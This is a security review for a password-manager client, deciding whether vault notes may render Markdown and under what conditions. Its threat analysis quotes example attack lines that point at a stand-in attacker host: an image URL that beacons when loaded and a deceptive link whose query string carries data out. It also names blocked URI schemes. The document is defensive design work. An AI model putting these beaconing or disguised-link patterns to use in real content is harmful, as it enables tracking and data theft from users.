# Notes Markdown Rendering — Security Review

Status: review conducted 2026-07-17. `FEATURES.md` defers Notes Markdown
formatting "pending a security review of rendering rich text over decrypted
secret content"; this document is that review. It evaluates the feature
against the posture in `CONTEXT.md` (confidentiality over implementation
speed, no added attack surface without clear benefit) and the stack rules in
`STACK.md` (Apple-native only, zero third-party runtime dependencies).

## What is being rendered, and from where

The Notes field decrypts at vault-mapping time (`VaultModels.swift`,
`notes: decrypt(cipher.notes, key)`) and renders in
`VaultItemDetailView.swift` as plain selectable text:
`Text(notes).textSelection(.enabled)`. The editor is a raw
`TextField("Notes", text: $draft.notes, axis: .vertical)`
(`ItemEditorView.swift`). Notes routinely hold exactly the secrets this app
exists to protect: recovery codes, seed phrases, PINs, security answers.

Critically, notes are **not** trustworthy just because they are inside the
vault. They arrive from other Bitwarden/Vaultwarden clients via sync, from
org members via shared collections (read-only org display shipped
2026-07-17), and from imports of LastPass/1Password/Apple/Bitwarden exports
(`WardenPortability`). Treat every note as untrusted input rendered adjacent
to secrets.

## Rendering pipeline options

**(a) SwiftUI `Text` + `AttributedString(markdown:)`, inline-only.**
Foundation's CommonMark parser (cmark-derived, Apple-shipped) run with
`interpretedSyntax: .inlineOnlyPreservingWhitespace`. Pure text
transformation: no network I/O, no script engine, no separate process, no
new dependency. Output is styled runs (bold, italic, strikethrough, code,
link attributes) laid out by the same `Text` view used today.

**(b) `AttributedString(markdown:)` with `.full` parsing.**
Same parser, plus block structure (headings, lists, blockquotes) delivered
as `PresentationIntent` attributes — which SwiftUI `Text` does not style by
itself; block styling requires an in-repo intent-to-style mapping pass. Same
security properties as (a); only more code. `allowsExtendedAttributes`
(Apple markdown extensions) is not needed and stays off.

**(c) `WKWebView` rendering (HTML from Markdown).**
**Rejected outright.** A web view puts decrypted secrets into a full browser
engine: a JavaScript execution surface, a network stack that fetches
subresources by default, a separate WebContent process outside the app's
memory-hygiene story ("prevent sensitive data lingering in memory",
app-switcher snapshot protections), and a history of renderer CVEs. It also
contradicts `STACK.md`'s intent — vault content confined to native SwiftUI —
and would demand a CSP/handler-hardening effort with no payoff over (a).
This option does not merely need mitigation; it violates the posture.

## Threat analysis

### 1. Remote content — beaconing and exfiltration

`![x](https://attacker.example/x.png)` in a note. If any renderer fetched
it, merely *opening the item* would leak the user's IP, a timestamp, and an
item-opened signal to an attacker-chosen host — and crafted per-item URLs
could encode which items exist. This is the classic tracking-pixel attack
transplanted into the vault.

Fact check: `AttributedString(markdown:)` does **not** fetch images. Parsing
performs no network I/O; image syntax becomes an `imageURL` attribute, and
SwiftUI `Text` does not render images at all — the attribute is inert. With
pipeline (a)/(b) the fetch is impossible by construction, not by policy.

**Rule: remote content must never load. Verdict: mitigated by construction
under (a)/(b); the fatal flaw of (c).** A negative test (note containing an
image URL, assert zero network requests) should pin this.

### 2. Links — tap-to-exfiltrate

`[View backup codes](https://attacker.example/?q=...)` renders as innocent
text; one tap opens the browser and beacons out — from a field the user
trusts implicitly, possibly authored by another org member or a poisoned
import. The existing codebase already has the precedent:
`normalizedURL(_:)` in `VaultItemDetailView.swift` deliberately refuses to
make `javascript:`/`data:`/`file:` URIs tappable.

Options, strictest first:

- **Inert links (recommended default):** strip the `.link` attribute after
  parsing; link text renders styled-but-untappable, destination discarded.
  Zero exfiltration surface.
- **Disclosed links:** render as `text (https://real-destination)` or route
  taps through `OpenURLAction` into a confirmation showing the full URL,
  http/https only (reusing the `normalizedURL` scheme filter). Acceptable
  only with the destination fully visible before any navigation.
- **Bare tappable links:** rejected. Link text masking the destination is
  precisely the attack.

**Verdict: safe only as inert-by-default; disclosed-with-confirmation is an
acceptable opt-in. Never silently tappable.**

### 3. Formatting as disguise

Markdown lets an author control emphasis and structure in a trusted field:
misleading link text (covered above), headings that lend false authority to
injected instructions in a shared org note ("IT: paste your code at…"), or
strikethrough/small-reading styles that de-emphasize a warning. Inline-only
parsing with a fixed, small style set (no color, no font-size control, no
HTML passthrough — CommonMark raw HTML must render as literal text, which is
Foundation's behavior in `Text`) keeps the author's power to disguise low.
Residual risk is social engineering, not a technical channel; it is the same
risk the plain-text field already carries, marginally amplified.
Parser DoS: cmark-family parsers are effectively linear, but pathological
nesting exists in the wild. Parse off the main thread, cap input length
(notes are already server-bounded to 10,000 chars), and fall back to plain
text on parse failure (`returnPartiallyParsedIfPossible` or catch-and-show-
raw). **Verdict: acceptable with those guards.**

### 4. Copy fidelity — byte-exact secrets

Today, selecting and copying the notes `Text` yields the stored bytes. Under
Markdown rendering, copying selected *displayed* text yields the styled
result, not the source: a stored `**GHJK-1234**` copies as `GHJK-1234`, and
worse, a recovery code that *happens* to contain `*`, `_`, `` ` ``, or `[`
is silently transformed in display, so display-copy diverges from the
stored secret. Users pasting recovery codes need byte-exact copies.

**Rule: the raw source must remain one action away.** Add an explicit
"Copy Notes" row action using `Clipboard.copyExpiring` on the **raw stored
string** (gaining the 60-second expiring/concealed posture notes currently
lack), and/or a rendered↔raw toggle. Display-selection copy may remain, but
the raw copy path is the guaranteed one. **Verdict: acceptable with a raw
copy affordance; unacceptable without.**

### 5. Search and edit paths

Search (`VaultView.applyingFilters`) matches name/username today and never
touches rendered output; if notes search is added, it must match the raw
source string. The editor already is raw (`TextField` on `draft.notes`) and
must stay raw: rendering is display-only, the stored EncString payload is
byte-identical whether or not the client renders Markdown — which also
preserves cross-client parity (Bitwarden clients treat notes as opaque
text). **Verdict: no change required; codify as conditions.**

### 6. Org/shared and imported notes

Covered throughout, called out for emphasis: org notes are authored by
*other people* and imports by *other software*. Every mitigation above must
hold with zero trust in the note author — which is why "inert by
construction" (no fetches possible, no silent navigation, no HTML) is the
bar, rather than trusting content because it decrypted successfully.

## Verdict

**ALLOW** — Markdown display for notes, restricted to:

- Pipeline (a): `AttributedString(markdown:)` inline styles — bold, italic,
  strikethrough, code spans; optionally (b)'s headings/lists via an in-repo
  `PresentationIntent` mapping. Apple parser only; no third-party renderer.
- Links inert by default (attribute stripped); at most opt-in
  tap-with-full-destination-confirmation, http/https only.
- Images and all remote content impossible by construction (never fetched,
  never rendered), pinned by a no-network test.
- Editor stays raw text; stored payload unchanged (display-only feature).
- Byte-exact raw copy via `Clipboard.copyExpiring`, plus a raw-view toggle.
- Parse off-main with length cap and plain-text fallback on failure.
- A per-note or global "render Markdown" setting defaulting is acceptable
  either way; rendering must be trivially disableable.

**REJECT** — any `WKWebView`/HTML-based rendering of vault content, and any
link presentation that hides the destination behind author-chosen text.

Conditions to clear the spec's deferral: all six ALLOW bullets implemented
and tested (specifically: the no-network test for image/remote syntax, an
inert-link test, and a copy-fidelity test asserting raw bytes on the
pasteboard), and no regression to the raw storage format on edit.

Can the feature clear review under these conditions? **Yes.** The Apple
inline-Markdown pipeline adds no network, script, or process surface; the
real risks (beaconing, tap-to-exfiltrate, copy divergence) are each closed
by construction or by a small explicit control.

Review outcome (2026-07-17): **accepted** by the owner; implementation authorized under the six ALLOW conditions.
